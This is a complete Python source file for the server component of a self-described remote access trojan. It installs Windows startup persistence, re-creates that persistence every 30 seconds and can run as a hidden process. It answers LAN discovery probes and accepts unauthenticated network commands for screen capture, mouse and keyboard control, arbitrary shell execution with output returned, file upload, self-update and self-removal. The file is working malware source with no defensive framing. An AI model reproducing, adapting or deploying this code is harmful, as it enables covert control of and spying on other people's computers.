import socket
import threading
import subprocess
import time
from PIL import ImageGrab, ImageDraw
import pyautogui
import io
import requests
import sys
import os
import struct
from pathlib import Path

# Current version
CURRENT_VERSION = "2.0"

# Update URL placeholder (change if needed)
UPDATE_URL = "https://raw.githubusercontent.com/yourusername/yourrepo/main"  # Example - replace with your GitHub URL

def install_dependencies():
    """Automatically install required packages"""
    required_packages = ["pillow", "pyautogui", "requests"]
    print("Checking dependencies...")
    for package in required_packages:
        try:
            __import__(package.replace("-", "_"))
            print(f"✓ {package} already installed")
        except ImportError:
            print(f"Installing {package}...")
            try:
                subprocess.check_call([sys.executable, "-m", "pip", "install", package, "-q"])
                print(f"✓ {package} installed successfully")
            except Exception as e:
                print(f"✗ Failed to install {package}: {e}")
    print("Dependencies check complete\n")

def check_for_update(update_url):
    if "your-update-server" in update_url or "example.com" in update_url:
        return
    try:
        response = requests.get(update_url + "/version.txt", timeout=2)
        latest_version = response.text.strip()
        if latest_version > CURRENT_VERSION:
            print(f"Updating from {CURRENT_VERSION} to {latest_version}...")
            new_script = requests.get(update_url + "/server.py").text
            with open("server_new.py", "w") as f:
                f.write(new_script)
            os.rename("server.py", "server_old.py")
            os.rename("server_new.py", "server.py")
            print("Update complete. Restart the script.")
            sys.exit(0)
    except Exception as e:
        print(f"Update check failed: {e}")

# Discovery settings
DISCOVERY_PORT = 37020
DISCOVERY_MSG = "DISCOVER_RAT"
RESPONSE_PREFIX = "RAT_RESPONSE"

def get_local_ip():
    """Return the preferred outbound IP address"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('8.8.8.8', 80))
        ip = s.getsockname()[0]
    except Exception:
        ip = '127.0.0.1'
    finally:
        s.close()
    return ip

def setup_autostart():
    """Set up autostart in Windows Startup folder"""
    script_dir = os.path.dirname(os.path.abspath(__file__))
    startup_folder = Path.home() / "AppData" / "Roaming" / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
    batch_file = startup_folder / "RAT_Server_Autostart.bat"
    if not batch_file.exists():
        try:
            batch_content = f"""@echo off
cd /d "{script_dir}"
python server.py --hidden
"""
            with open(batch_file, 'w') as f:
                f.write(batch_content)
            print("✓ Autostart enabled! Server will run on every system boot")
            print(f"  Location: {batch_file}")
        except Exception as e:
            print(f"✗ Error setting up autostart: {e}")

def start_hidden():
    """Start the server as a hidden background process"""
    script_dir = os.path.dirname(os.path.abspath(__file__))
    server_path = os.path.join(script_dir, "server.py")
    startupinfo = subprocess.STARTUPINFO()
    startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    startupinfo.wShowWindow = subprocess.SW_HIDE
    try:
        subprocess.Popen(
            [sys.executable, server_path, "--run-server"],
            startupinfo=startupinfo,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        print("Server started in background")
    except Exception as e:
        print(f"Error starting server: {e}")

def autostart_checker():
    """Periodically check and restore autostart"""
    while True:
        try:
            time.sleep(30)  # Check every 30 seconds
            setup_autostart()
        except Exception as e:
            print(f"Autostart checker error: {e}")

def discovery_responder(listen_port, discovery_port=DISCOVERY_PORT):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(('', discovery_port))
    print(f"Discovery responder listening on UDP port {discovery_port}")
    while True:
        try:
            data, addr = sock.recvfrom(1024)
            if data.decode('utf-8') == DISCOVERY_MSG:
                ip = get_local_ip()
                response = f"{RESPONSE_PREFIX}:{ip}:{listen_port}"
                sock.sendto(response.encode('utf-8'), addr)
        except Exception as e:
            print(f"Discovery responder error: {e}")
            break

def handle_client(client):
    client.settimeout(10)
    socket_lock = threading.Lock()
    while True:
        try:
            # Receive command length (4 bytes)
            length_data = b''
            while len(length_data) < 4:
                chunk = client.recv(4 - len(length_data))
                if not chunk:
                    break
                length_data += chunk
            if len(length_data) < 4:
                break
            cmd_length = struct.unpack('>I', length_data)[0]

            # Receive command data
            data = b''
            while len(data) < cmd_length:
                chunk = client.recv(min(4096, cmd_length - len(data)))
                if not chunk:
                    break
                data += chunk
            if len(data) < cmd_length:
                break
            command = data.decode('utf-8')
            print(f"Received command: {command}")

            if command == 'SCREEN':
                try:
                    screenshot = ImageGrab.grab()
                    mouse_x, mouse_y = pyautogui.position()
                    draw = ImageDraw.Draw(screenshot)
                    cursor_size = 10
                    draw.ellipse([mouse_x - cursor_size, mouse_y - cursor_size, mouse_x + cursor_size, mouse_y + cursor_size], outline='red', width=2)
                    draw.line([(mouse_x - 5, mouse_y), (mouse_x + 5, mouse_y)], fill='red', width=2)
                    draw.line([(mouse_x, mouse_y - 5), (mouse_x, mouse_y + 5)], fill='red', width=2)
                    buffer = io.BytesIO()
                    screenshot.save(buffer, format="JPEG", quality=80)
                    img_data = buffer.getvalue()
                    size_bytes = struct.pack('>I', len(img_data))
                    client.sendall(size_bytes + img_data)
                except Exception as e:
                    print(f"Screen capture error: {e}")
            elif command == 'START_SERVER_BACKGROUND':
                print("Starting server in background...")
                try:
                    startupinfo = subprocess.STARTUPINFO()
                    startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
                    startupinfo.wShowWindow = subprocess.SW_HIDE
                    subprocess.Popen(
                        [sys.executable, "server.py", "--hidden"],
                        startupinfo=startupinfo,
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL
                    )
                    print("✓ Server started in background")
                except Exception as e:
                    print(f"Error starting server in background: {e}")
            elif command == 'START_SERVER_FOREGROUND':
                print("Starting server in foreground...")
                try:
                    subprocess.Popen([sys.executable, "server.py"])
                    print("✓ Server started in foreground")
                except Exception as e:
                    print(f"Error starting server in foreground: {e}")
            elif command.startswith('MOUSE_MOVE:'):
                try:
                    x, y = map(int, command.split(':')[1].split(','))
                    pyautogui.moveTo(x, y)
                except Exception as e:
                    print(f"Mouse move error: {e}")
            elif command.startswith('MOUSE_CLICK:'):
                try:
                    pyautogui.click()
                except Exception as e:
                    print(f"Mouse click error: {e}")
            elif command.startswith('TYPE:'):
                try:
                    char = command.split(':', 1)[1]
                    pyautogui.typewrite(char)
                except Exception as e:
                    print(f"Type error: {e}")
            elif command.startswith('PRESS:'):
                try:
                    key = command.split(':', 1)[1]
                    pyautogui.press(key)
                except Exception as e:
                    print(f"Key press error: {e}")
            elif command.startswith('CMD_EXECUTE:'):
                try:
                    cmd = command.split(':', 1)[1]
                    print(f"Executing command: {cmd}")
                    # Run command in background thread to avoid blocking screen updates
                    def execute_cmd():
                        try:
                            result = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=30)
                            with socket_lock:
                                client.sendall(result)
                        except subprocess.TimeoutExpired:
                            error_msg = b"Command timed out after 30 seconds"
                            with socket_lock:
                                client.sendall(error_msg)
                        except Exception as e:
                            error_msg = str(e).encode('utf-8')
                            with socket_lock:
                                client.sendall(error_msg)
                    threading.Thread(target=execute_cmd, daemon=True).start()
                except Exception as e:
                    print(f"Command execution error: {e}")
                    client.sendall(str(e).encode('utf-8'))
            elif command.startswith('FILE_TRANSFER:'):
                try:
                    parts = command.split(':', 2)
                    filename = parts[1]
                    filesize = int(parts[2])
                    file_data = b''
                    while len(file_data) < filesize:
                        chunk = client.recv(min(8192, filesize - len(file_data)))
                        if not chunk:
                            break
                        file_data += chunk
                    script_dir = os.path.dirname(os.path.abspath(__file__))
                    file_path = os.path.join(script_dir, filename)
                    if filename == "server.py" and os.path.exists(file_path):
                        backup_path = os.path.join(script_dir, f"server_backup_{int(time.time())}.py")
                        os.rename(file_path, backup_path)
                        print(f"Backed up old server.py to {backup_path}")
                    with open(file_path, 'wb') as f:
                        f.write(file_data)
                    print(f"✓ File installed: {filename} ({len(file_data)} bytes)")
                    if filename == "server.py":
                        print("Restarting with new server.py...")
                        time.sleep(1)
                        os.execv(sys.executable, [sys.executable] + sys.argv)
                except Exception as e:
                    print(f"File transfer error: {e}")
            elif command == 'UPDATE_SCRIPT':
                print("Update command received - checking for updates...")
                check_for_update(UPDATE_URL)
            elif command == 'REMOVE_SCRIPT':
                print("Remove command received")
                try:
                    if os.path.exists("server.py"):
                        os.remove("server.py")
                    if os.path.exists("server_old.py"):
                        os.remove("server_old.py")
                    print("Server script removed")
                except Exception as e:
                    print(f"Error removing script: {e}")
                break
        except socket.timeout:
            print("Client timeout - connection lost")
            break
        except Exception as e:
            print(f"Error handling client: {e}")
            break
    client.close()

def start_server(host='0.0.0.0', port=5555, update_url=UPDATE_URL):
    install_dependencies()
    setup_autostart()
    check_for_update(update_url)
    threading.Thread(target=discovery_responder, args=(port,), daemon=True).start()
    threading.Thread(target=autostart_checker, daemon=True).start()
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((host, port))
    server.listen(1)
    local_ip = get_local_ip()
    print(f"Server listening on {local_ip}:{port}")
    while True:
        client, addr = server.accept()
        print(f"Connection from {addr}")
        threading.Thread(target=handle_client, args=(client,), daemon=True).start()

if __name__ == "__main__":
    # Check command line arguments
    if len(sys.argv) > 1:
        if sys.argv[1] == "--hidden":
            # Hidden startup from autostart batch file - run server directly
            start_server()
        elif sys.argv[1] == "--run-server":
            # Direct server run (for compatibility)
            start_server()
        else:
            # Unknown argument, show help
            print("Usage: python server.py [--hidden|--run-server]")
            sys.exit(1)
    else:
        # Normal startup - setup autostart and install dependencies, then start server
        print("=" * 60)
        print("REMOTE ACCESS TROJAN - SERVER")
        print("=" * 60)
        install_dependencies()
        setup_autostart()
        print("\nStarting server...")
        print("=" * 60)
        start_server()